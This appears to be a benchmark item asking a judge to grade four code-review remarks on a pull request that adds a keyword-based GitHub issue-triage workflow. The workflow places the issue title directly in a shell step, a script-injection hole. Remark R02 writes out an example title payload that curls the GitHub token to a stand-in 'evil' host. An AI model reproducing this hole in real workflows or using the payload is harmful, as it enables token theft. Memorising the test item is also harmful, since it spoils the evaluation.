# Judge input item-316

Judge every remark below with the rules in judge/RUBRIC.md and write judge/verdicts/item-316.json. Use only this file and the rubric.

=== PR (as the reviewer saw it) ===
--PR Info--

Today's Date: 2026-12-05

Title: 'feature'

Branch: 'feature'

PR Description:
======
Update service code
======


The PR code diff:
======


## File: 'CONTRIBUTING.md'

@@ -2,7 +2,15 @@
__new hunk__
2  
3  ## Reporting issues
4  
5 +Open an issue with the steps to reproduce, what you expected and what happened instead.
6 +
7 +When an issue is opened or edited, the `issue-triage` workflow adds labels whose keywords appear in its title or
8 +body as whole words, as listed in `.github/triage-keywords.txt` (for example `crash` or `traceback` give `bug`;
9 +`expo` does not match `export`). Case and punctuation are ignored. Labels are only
10 +added, never removed, so a maintainer can still correct them by hand. Keywords for labels that do not exist in the
11 +repository are ignored. Issues opened or edited by bots are skipped.
12 +
13 +To change the keywords, edit `.github/triage-keywords.txt` and run `bash scripts/triage/labels-for.test.sh`.
14  
15  ## Pull requests
16  
__old hunk__
 
 ## Reporting issues
 
-Open an issue with the steps to reproduce, what you expected and what happened instead. A maintainer adds labels.
 
 ## Pull requests
 


## File: 'scripts/triage/labels-for.sh'

@@ -0,0 +1,55 @@
__new hunk__
1 +#!/usr/bin/env bash
2 +# Print, comma-separated, the labels whose keywords occur as whole words in an issue's title or body. Case and
3 +# punctuation do not matter: both sides are lowered and every run of other characters counts as one space.
4 +#   usage: labels-for.sh <keywords file> <title> <body> [<file of existing labels, one per line>]
5 +# Keywords file lines look like `bug: crash, exception, traceback`; `#` lines and blank lines are skipped.
6 +# With the fourth argument, labels that do not exist in the repository are dropped.
7 +set -euo pipefail
8 +
9 +if [[ $# -lt 3 || $# -gt 4 ]]; then
10 +  echo "usage: labels-for.sh <keywords file> <title> <body> [<existing labels file>]" >&2
11 +  exit 2
12 +fi
13 +keywords_file=$1
14 +existing_file=${4:-}
15 +
16 +words_of() {
17 +  local lowered=${1,,} parts=()
18 +  read -r -a parts <<<"${lowered//[^a-z0-9]/ }"
19 +  printf '%s' "${parts[*]}"
20 +}
21 +
22 +text=" $(words_of "$2 $3") "
23 +picked=()
24 +while IFS= read -r line || [[ -n $line ]]; do
25 +  [[ -z ${line//[[:space:]]/} || $line == \#* ]] && continue
26 +  if [[ $line != *:* ]]; then
27 +    echo "labels-for: not 'label: keywords' in $keywords_file: $line" >&2
28 +    exit 1
29 +  fi
30 +  read -r label <<<"${line%%:*}"
31 +  IFS=',' read -r -a words <<<"${line#*:}"
32 +  for word in "${words[@]}"; do
33 +    needle=$(words_of "$word")
34 +    [[ -n $needle ]] || continue
35 +    if [[ $text == *" $needle "* ]]; then
36 +      picked+=("$label")
37 +      break
38 +    fi
39 +  done
40 +done <"$keywords_file"
41 +
42 +if [[ -n $existing_file ]]; then
43 +  kept=()
44 +  for label in "${picked[@]}"; do
45 +    if grep -qxF -- "$label" "$existing_file"; then
46 +      kept+=("$label")
47 +    fi
48 +  done
49 +  picked=("${kept[@]}")
50 +fi
51 +
52 +(
53 +  IFS=,
54 +  printf '%s\n' "${picked[*]}"
55 +)


## File: 'scripts/triage/labels-for.test.sh'

@@ -0,0 +1,52 @@
__new hunk__
1 +#!/usr/bin/env bash
2 +# Tests for labels-for.sh.
3 +#   bash scripts/triage/labels-for.test.sh
4 +set -euo pipefail
5 +
6 +script=$(cd "$(dirname "$0")" && pwd)/labels-for.sh
7 +tmp=$(mktemp -d)
8 +trap 'rm -rf "$tmp"' EXIT
9 +printf '# comment\n\nbug: crash, exception\nperformance: slow ,timeout\nquestion: how do i\ndocs: [faq]\narea/mobile: expo, ios\narea/payments: stripe' \
10 +  >"$tmp/keywords"
11 +printf 'bug\nperformance\nquestion\n' >"$tmp/existing"
12 +
13 +failures=0
14 +expect() {
15 +  local want=$1 got
16 +  shift
17 +  got=$(bash "$script" "$tmp/keywords" "$@")
18 +  if [[ $got != "$want" ]]; then
19 +    echo "FAIL: labels-for.sh $* -> '$got', want '$want'" >&2
20 +    failures=$((failures + 1))
21 +  fi
22 +}
23 +
24 +expect 'bug' 'App: CRASH on start!' ''
25 +expect '' 'App crashes on start' ''
26 +expect '' 'Export fails in two scenarios' 'see the exposition'
27 +expect 'area/mobile' 'Expo build fails on iOS' ''
28 +expect 'question' 'how   do I' 'export?'
29 +expect 'bug,performance' 'Slow page' 'then an Exception is thrown'
30 +expect 'question' 'How do I export?' ''
31 +expect 'area/payments' 'Stripe webhook' ''
32 +expect '' 'Feature request' 'please add dark mode'
33 +expect 'docs' 'see the FAQ page' ''
34 +expect '' 'faqs' ''
35 +expect 'bug' 'Stripe crash' '' "$tmp/existing"
36 +expect '' 'Stripe webhook' '' "$tmp/existing"
37 +
38 +if bash "$script" "$tmp/keywords" only-title 2>/dev/null; then
39 +  echo "FAIL: missing body argument was accepted" >&2
40 +  failures=$((failures + 1))
41 +fi
42 +printf 'no colon here\n' >"$tmp/bad"
43 +if bash "$script" "$tmp/bad" title body 2>/dev/null; then
44 +  echo "FAIL: a line without a colon was accepted" >&2
45 +  failures=$((failures + 1))
46 +fi
47 +
48 +if ((failures > 0)); then
49 +  echo "$failures test(s) failed" >&2
50 +  exit 1
51 +fi
52 +echo "labels-for: all tests passed"


## File: '.github/triage-keywords.txt'

@@ -0,0 +1,8 @@
__new hunk__
1 +# label: keywords (whole words or phrases in the title or body; case and punctuation are ignored)
2 +bug: crash, crashes, crashed, exception, traceback, stack trace, regression, 500 error
3 +performance: slow, timeout, timeouts, latency, memory leak, high cpu
4 +docs: documentation, readme, typo, typos, docs
5 +question: how do i, how to, is it possible
6 +security: vulnerability, xss, csrf, injection, cve
7 +area/payments: stripe, invoice, invoices, refund, refunds, checkout
8 +area/mobile: android, ios, react native, expo


## File: '.github/workflows/issue-triage.yml'

@@ -0,0 +1,44 @@
__new hunk__
1 +name: issue-triage
2 +
3 +on:
4 +  issues:
5 +    types: [opened, edited]
6 +
7 +permissions:
8 +  contents: read
9 +  issues: write
10 +
11 +concurrency:
12 +  group: issue-triage-${{ github.event.issue.number }}
13 +  cancel-in-progress: true
14 +
15 +jobs:
16 +  label:
17 +    if: github.event.sender.type != 'Bot'
18 +    runs-on: ubuntu-latest
19 +    timeout-minutes: 5
20 +    env:
21 +      GH_TOKEN: ${{ github.token }}
22 +      ISSUE_BODY: ${{ github.event.issue.body }}
23 +    steps:
24 +      - uses: actions/checkout@v4
25 +        with:
26 +          persist-credentials: false
27 +
28 +      - name: Existing labels
29 +        run: |
30 +          gh label list --repo "$GITHUB_REPOSITORY" --limit 500 --json name --jq '.[].name' \
31 +            > "$RUNNER_TEMP/labels.txt"
32 +
33 +      - name: Pick labels
34 +        id: pick
35 +        run: |
36 +          title="${{ github.event.issue.title }}"
37 +          labels=$(bash scripts/triage/labels-for.sh .github/triage-keywords.txt "$title" "$ISSUE_BODY" "$RUNNER_TEMP/labels.txt")
38 +          echo "labels=$labels" >> "$GITHUB_OUTPUT"
39 +
40 +      - name: Apply labels
41 +        if: steps.pick.outputs.labels != ''
42 +        env:
43 +          LABELS: ${{ steps.pick.outputs.labels }}
44 +        run: gh issue edit ${{ github.event.issue.number }} --repo "$GITHUB_REPOSITORY" --add-label "$LABELS"
======


Response (should be a valid YAML, and nothing else):
```yaml
=== END OF PR ===

=== REMARKS TO JUDGE (4) ===

--- R01 ---
file: .github/workflows/issue-triage.yml
lines: 36
header: Command Injection
content:
The issue title is interpolated directly into the shell script via `${{ github.event.issue.title }}` on the `run` line. If the title contains shell metacharacters such as `$(...)` or backticks, they would be executed as commands on the runner. The title should be passed through the `env` block (as `ISSUE_BODY` already is) so it is set as a literal environment variable rather than being interpreted by the shell.

--- R02 ---
file: .github/workflows/issue-triage.yml
lines: 33-37
header: Script Injection
content:
The issue title is interpolated directly into the `run` script (`title="${{ github.event.issue.title }}"`). GitHub Actions performs textual expression substitution before the shell runs, so any title containing shell metacharacters is executed. An attacker who can open an issue can set the title to something like `x" $(curl -s http://evil/?t=$(gh auth token)) "` and run arbitrary commands in this job, which holds `issues: write` and `GH_TOKEN`. The issue body is correctly passed through `ISSUE_BODY` env; the title needs the same treatment.

--- R03 ---
file: .github/workflows/issue-triage.yml
lines: 40-44
header: Label Application Bug
content:
The script outputs comma-separated labels (e.g. "bug,performance"), but `gh issue edit --add-label` expects individual label names as separate arguments. Passing the comma-separated string as a single argument would attempt to add a label literally named "bug,performance", causing the step to fail whenever more than one label is selected.

--- R04 ---
file: scripts/triage/labels-for.sh
lines: 25
header: Comment Parsing
content:
Blank lines are detected after stripping whitespace, but the comment check only matches a `#` in column 0. An indented comment in `.github/triage-keywords.txt` (e.g. `  # TODO`) is therefore treated as a data line, hits the "not 'label: keywords'" branch and makes the script exit 1, which fails the triage step and applies no labels at all. Only triggers when someone indents a comment line in the keywords file.

=== END OF REMARKS ===
